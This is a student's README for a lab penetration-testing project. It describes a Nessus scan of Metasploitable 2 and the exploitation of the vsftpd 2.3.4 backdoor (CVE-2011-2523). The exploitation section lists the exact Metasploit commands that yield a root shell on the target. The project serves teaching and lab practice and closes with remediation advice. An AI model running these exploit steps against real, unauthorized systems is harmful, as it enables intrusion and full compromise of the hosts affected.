# CyberSec VA/PT Assessment v2

A hands-on cybersecurity project focused on **Vulnerability Assessment (VA)** and **Penetration Testing (PT)** using **Kali Linux**, **Nessus Essentials**, **Metasploitable 2**, and the **Metasploit Framework**.

---

## 📌 Project Overview

This project demonstrates practical cybersecurity skills by:

- Performing vulnerability scanning with Nessus Essentials
- Analyzing security weaknesses
- Exploiting a vulnerable service using Metasploit
- Writing a professional penetration testing report

The assessment was completed in a virtual lab environment using Kali Linux and Metasploitable 2.

---

## 🛠️ Technologies & Tools Used

| Tool | Purpose |
|------|---------|
| Kali Linux | Attacker/Pentesting machine |
| Metasploitable 2 | Vulnerable target machine |
| Nessus Essentials | Vulnerability scanning |
| Metasploit Framework | Exploitation framework |
| VirtualBox / VMware | Virtual lab setup |

---

## 🧪 Lab Environment

- **Attacker Machine:** Kali Linux
- **Target Machine:** Metasploitable 2
- **Network Type:** Host-Only Network
- **VA Tool:** Nessus Essentials
- **Exploitation Tool:** Metasploit Framework

---

# 📋 Vulnerability Assessment (VA)

## ✅ Nessus Scan Configuration

| Item | Value |
|------|------|
| Scan Name | Meta |
| Target IP | 192.168.50.15 |
| Scan Policy | Basic Network Scan |
| Scan Duration | ~21 Minutes |

### Severity Results

| Severity | Count |
|----------|------|
| Critical | 10 |
| High | 6 |
| Medium | 25 |
| Low | 9 |
| Informational | 140 |

---

## 🔍 Key Vulnerabilities Identified

### 1. UnrealIRCd Backdoor Detection
- **Severity:** Critical
- **Impact:** Remote unauthorized access
- **Risk:** Full system compromise

### 2. TLS 1.0 Protocol Detection
- **Severity:** Medium
- **Issue:** Weak cryptographic protocol enabled
- **Recommendation:** Upgrade to TLS 1.2/1.3

---

## 🌐 Open Ports & Services Detected

| Port | Service | Risk |
|------|----------|------|
| 21 | FTP (vsftpd 2.3.4) | Backdoor vulnerability |
| 22 | SSH | Weak key generation |
| 23 | Telnet | Unencrypted communication |
| 25 | SMTP | SSL DROWN vulnerability |
| 80 | HTTP | Unsupported Ubuntu version |
| 445 | Samba | Badlock vulnerability |

---

# 💥 Penetration Testing (PT)

## 🎯 Exploited Service

| Target | Details |
|--------|---------|
| Service | vsftpd 2.3.4 |
| Port | 21 |
| CVE | CVE-2011-2523 |
| Severity | Critical |

---

## ⚡ Exploitation Process

### Metasploit Module Used

```bash
exploit/unix/ftp/vsftpd_234_backdoor
```

### Commands Executed

```bash
msfconsole
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.50.15
run
whoami
```

---

## ✅ Exploitation Result

The exploit successfully triggered the hidden backdoor in the vulnerable FTP service and provided a **root shell** on the target system.

### Access Level Obtained

```bash
root
```

This means the attacker gained full administrative privileges over the machine.

---

## 🧠 Post-Exploitation Commands

| Command | Purpose |
|---------|---------|
| sysinfo | View system information |
| ifconfig | Display network configuration |

---

# 📄 Executive Summary

This project successfully demonstrated how outdated and vulnerable services can be exploited by attackers to gain complete control over a system. Using Nessus Essentials, multiple critical vulnerabilities were identified on the Metasploitable 2 target machine. One of these vulnerabilities, the vsftpd 2.3.4 backdoor (CVE-2011-2523), was successfully exploited using Metasploit Framework. The attack resulted in root-level access to the target server without requiring valid credentials. The findings highlight the importance of patch management, secure configurations, and disabling outdated services. Immediate remediation and software upgrades are strongly recommended.

---

# 📂 Project Structure

```bash
CyberSec_VA_PT_Assessment/
│
├── README.md
├── report.docx
├── screenshots/
│   ├── va1_scan_config.png
│   ├── va1_scan_summary.png
│   ├── va2_critical_finding.png
│   ├── va2_medium_finding.png
│   ├── pt1_exploit_result.png
│   └── pt1_post_commands.png
```

---

# 🚨 Disclaimer

This project was conducted in a controlled lab environment for educational purposes only. Do not attempt these techniques on systems without proper authorization.

---

# 👨‍💻 Author

**Arman Kayes**  
Student ID: 2022200011009

---

# 📜 License

This project is intended for educational and academic use only.
